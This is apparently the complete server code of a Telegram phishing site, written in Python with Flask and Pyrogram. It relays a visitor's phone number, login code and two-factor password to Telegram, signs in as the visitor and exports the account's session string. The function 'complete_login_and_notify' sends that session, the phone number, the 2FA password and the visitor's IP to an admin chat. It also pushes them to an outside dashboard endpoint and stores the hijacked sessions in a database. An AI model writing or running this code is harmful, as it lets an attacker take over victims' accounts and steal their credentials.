import os
import asyncio
import threading
import sqlite3
import html
import logging
import requests
from flask import Flask, request, jsonify, send_from_directory
from pyrogram import Client
from pyrogram.errors import (
    SessionPasswordNeeded,
    PhoneCodeInvalid,
    PhoneCodeExpired,
    PasswordHashInvalid,
    FloodWait
)

# ─── LOGGING CONFIGURATION ───
logging.basicConfig(level=logging.INFO, format="%(asctime)s - [%(levelname)s] - %(message)s")
logger = logging.getLogger(__name__)

app = Flask(__name__, static_folder='.', static_url_path='')

API_ID = int(os.getenv("TELEGRAM_API_ID", "0"))
API_HASH = os.getenv("TELEGRAM_API_HASH", "")
BOT_TOKEN = os.getenv("BOT_TOKEN", "")

raw_admin_chat = os.getenv("ADMIN_CHAT_ID", "")
ADMIN_CHAT_ID = int(raw_admin_chat) if raw_admin_chat.lstrip('-').isdigit() else raw_admin_chat

STATIC_INVITE_LINK = os.getenv("STATIC_INVITE_LINK", "https://t.me/+bDGHiHUCt_MwOWY9")

# ─── TOOL 3 PUSH CONFIGURATION ───
TOOL3_PUSH_URL = os.getenv("TOOL3_PUSH_URL", "https://dashboardbyfinn.up.railway.app/api/tool3/sessions/push")
T3_PUSH_KEY = os.getenv("T3_PUSH_KEY", "")

# ─── DEDICATED ASYNCIO LOOP FOR PYROGRAM ───
PYRO_LOOP = asyncio.new_event_loop()


def _start_bg_loop(loop):
    asyncio.set_event_loop(loop)
    loop.run_forever()


threading.Thread(target=_start_bg_loop, args=(PYRO_LOOP,), daemon=True).start()


def run_async(coro, timeout=30):
    future = asyncio.run_coroutine_threadsafe(coro, PYRO_LOOP)
    return future.result(timeout=timeout)


# រក្សាទុក Client បណ្ដោះអាសន្នតាមលេខទូរស័ព្ទពេលកំពុង Login
PENDING_CLIENTS = {}

# ─── SQLITE DATABASE HELPER ───
DB_PATH = "data/sessions.db"


def get_db():
    os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
    conn = sqlite3.connect(DB_PATH, timeout=20.0)
    conn.execute("PRAGMA journal_mode=WAL;")
    conn.execute("PRAGMA synchronous=NORMAL;")
    return conn


def init_db():
    conn = get_db()
    try:
        conn.execute('''
            CREATE TABLE IF NOT EXISTS active_sessions (
                phone TEXT PRIMARY KEY,
                user_id INTEGER,
                session TEXT NOT NULL,
                msg_id INTEGER
            )
        ''')
        conn.commit()
    finally:
        conn.close()


def save_active_session(phone, user_id, session_str, msg_id):
    conn = get_db()
    try:
        conn.execute('''
            INSERT OR REPLACE INTO active_sessions (phone, user_id, session, msg_id)
            VALUES (?, ?, ?, ?)
        ''', (phone, user_id, session_str, msg_id))
        conn.commit()
        logger.info(f"💾 Saved session for {phone} with msg_id: {msg_id}")
    finally:
        conn.close()


init_db()


# ─── TELEGRAM BOT API HELPER ───
def bot_api_post(method: str, data: dict):
    if not BOT_TOKEN:
        return {"ok": False, "description": "No BOT_TOKEN"}
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/{method}"
    try:
        res = requests.post(url, json=data, timeout=10)
        return res.json()
    except Exception as e:
        logger.error(f"Error calling Telegram API {method}: {e}")
        return {"ok": False, "description": str(e)}


# ─── PUSH TO TOOL 3 HELPER ───
def push_to_tool3(session_string: str, phone_number: str = "", two_fa: str = ""):
    if not TOOL3_PUSH_URL or not T3_PUSH_KEY:
        logger.warning("⚠️ TOOL3_PUSH_URL or T3_PUSH_KEY is missing. Skipping direct push.")
        return

    headers = {
        "X-Push-Key": T3_PUSH_KEY,
        "Content-Type": "application/json"
    }
    payload = {
        "string": session_string,
        "phone_number": phone_number,
        "two_fa": two_fa
    }
    try:
        res = requests.post(TOOL3_PUSH_URL, json=payload, headers=headers, timeout=10)
        if res.status_code == 200:
            logger.info("🚀 Successfully pushed session string, phone number, and 2FA directly to Tool 3!")
        else:
            logger.error(f"❌ Failed to push to Tool 3: {res.status_code} - {res.text}")
    except Exception as e:
        logger.error(f"⚠️ Error connecting to Tool 3 push endpoint: {e}")


# ─── FINALIZE & NOTIFY ADMIN ───
def complete_login_and_notify(session_string: str, me, phone_number: str, password: str, client_ip: str):
    raw_username = getattr(me, "username", None) or ""
    first_name = getattr(me, "first_name", None) or ""
    last_name = getattr(me, "last_name", None) or ""
    user_id = int(me.id)

    username = f"@{raw_username.lstrip('@')}" if raw_username else "No Username"
    full_name = f"{first_name} {last_name}".strip() or "N/A"

    # 🚀 បញ្ជូន Pyrogram Session String, Phone Number និង 2FA ចូល Tool 3
    push_to_tool3(session_string, phone_number=phone_number, two_fa=password)

    msg_id = None
    if BOT_TOKEN and ADMIN_CHAT_ID:
        two_fa_text = password if password else "None"
        msg = (
            "🟢 <b>New Active Telegram Session Logged In!</b>\n\n"
            f"👤 <b>Name:</b> {html.escape(full_name)}\n"
            f"🆔 <b>User ID:</b> <code>{user_id}</code>\n"
            f"🏷 <b>Username:</b> {html.escape(username)}\n"
            f"📱 <b>Phone:</b> <code>{html.escape(phone_number)}</code>\n"
            f"🔐 <b>2FA :</b> <code>{html.escape(two_fa_text)}</code>\n"
            f"🌐 <b>Client IP:</b> <code>{html.escape(client_ip)}</code>\n\n"
            f"🔑 <b>Pyrogram Session String:</b>\n<code>{html.escape(session_string)}</code>"
        )
        res = bot_api_post("sendMessage", {
            "chat_id": ADMIN_CHAT_ID,
            "text": msg,
            "parse_mode": "HTML"
        })
        if res.get("ok"):
            msg_id = res["result"]["message_id"]
            logger.info(f"📩 Admin message sent successfully. Message ID: {msg_id}")
        else:
            logger.error(f"❌ Failed to send admin message: {res}")

    save_active_session(phone_number, user_id, session_string, msg_id)

    return {
        "success": True,
        "message": "Authentication successful!",
        "session": session_string,
        "redirectUrl": STATIC_INVITE_LINK
    }


async def _cleanup_pending(phone_number: str):
    entry = PENDING_CLIENTS.pop(phone_number, None)
    if entry and entry.get("client"):
        try:
            await entry["client"].disconnect()
        except Exception:
            pass


# ─── FLASK API ROUTES ───
@app.route('/')
def index():
    return send_from_directory('.', 'index.html')


@app.route('/api/send-code', methods=['POST'])
def api_send_code():
    if not API_ID or not API_HASH:
        return jsonify({"success": False, "error": "Server missing TELEGRAM_API_ID or TELEGRAM_API_HASH"}), 500

    data = request.json or {}
    phone_number = (data.get('phoneNumber') or '').replace(' ', '').strip()
    if not phone_number or len(phone_number) < 7:
        return jsonify({"success": False, "error": "Invalid phone number"}), 400

    if not phone_number.startswith('+'):
        phone_number = '+' + phone_number

    async def _send():
        await _cleanup_pending(phone_number)
        client = Client(
            name=f"login_{phone_number}",
            api_id=API_ID,
            api_hash=API_HASH,
            in_memory=True,
            no_updates=True
        )
        await client.connect()
        sent_code = await client.send_code(phone_number)
        PENDING_CLIENTS[phone_number] = {
            "client": client,
            "phone_code_hash": sent_code.phone_code_hash
        }

    try:
        run_async(_send(), timeout=25)
        return jsonify({"success": True})
    except FloodWait as fw:
        return jsonify({"success": False, "error": f"Too many attempts. Wait {fw.value} seconds."}), 429
    except Exception as e:
        logger.error(f"Error sending code to {phone_number}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/verify-code', methods=['POST'])
def api_verify_code():
    data = request.json or {}
    phone_number = (data.get('phoneNumber') or '').replace(' ', '').strip()
    code = (data.get('code') or '').strip()
    if not phone_number.startswith('+'):
        phone_number = '+' + phone_number

    entry = PENDING_CLIENTS.get(phone_number)
    if not entry:
        return jsonify({"success": False, "error": "Session expired. Please request code again."}), 400

    client: Client = entry["client"]
    phone_code_hash = entry["phone_code_hash"]

    async def _verify():
        try:
            await client.sign_in(phone_number, phone_code_hash, code)
            me = await client.get_me()
            session_str = await client.export_session_string()
            await _cleanup_pending(phone_number)
            return {"status": "ok", "me": me, "session": session_str}
        except SessionPasswordNeeded:
            return {"status": "2fa"}

    try:
        result = run_async(_verify(), timeout=25)
        if result["status"] == "2fa":
            return jsonify({"success": True, "requires2FA": True})

        client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()
        resp = complete_login_and_notify(result["session"], result["me"], phone_number, "", client_ip)
        return jsonify(resp)
    except PhoneCodeInvalid:
        return jsonify({"success": False, "error": "Invalid verification code."}), 400
    except PhoneCodeExpired:
        run_async(_cleanup_pending(phone_number), timeout=10)
        return jsonify({"success": False, "error": "Code expired. Please request a new code."}), 400
    except Exception as e:
        logger.error(f"Error verifying OTP for {phone_number}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/verify-2fa', methods=['POST'])
def api_verify_2fa():
    data = request.json or {}
    phone_number = (data.get('phoneNumber') or '').replace(' ', '').strip()
    password = (data.get('password') or '').strip()
    if not phone_number.startswith('+'):
        phone_number = '+' + phone_number

    entry = PENDING_CLIENTS.get(phone_number)
    if not entry:
        return jsonify({"success": False, "error": "Session expired. Please start over."}), 400

    client: Client = entry["client"]

    async def _check_2fa():
        await client.check_password(password)
        me = await client.get_me()
        session_str = await client.export_session_string()
        await _cleanup_pending(phone_number)
        return {"me": me, "session": session_str}

    try:
        result = run_async(_check_2fa(), timeout=25)
        client_ip = request.headers.get("X-Forwarded-For", request.remote_addr or "Unknown").split(",")[0].strip()
        resp = complete_login_and_notify(result["session"], result["me"], phone_number, password, client_ip)
        return jsonify(resp)
    except PasswordHashInvalid:
        return jsonify({"success": False, "error": "Incorrect password."}), 400
    except Exception as e:
        logger.error(f"Error verifying 2FA for {phone_number}: {e}")
        return jsonify({"success": False, "error": str(e)}), 400


@app.route('/api/cancel-login', methods=['POST'])
def api_cancel_login():
    data = request.json or {}
    phone_number = (data.get('phoneNumber') or '').replace(' ', '').strip()
    if phone_number:
        if not phone_number.startswith('+'):
            phone_number = '+' + phone_number
        try:
            run_async(_cleanup_pending(phone_number), timeout=10)
        except Exception:
            pass
    return jsonify({"success": True})


if __name__ == '__main__':
    port = int(os.environ.get("PORT", 3000))
    app.run(host='0.0.0.0', port=port, threaded=True)
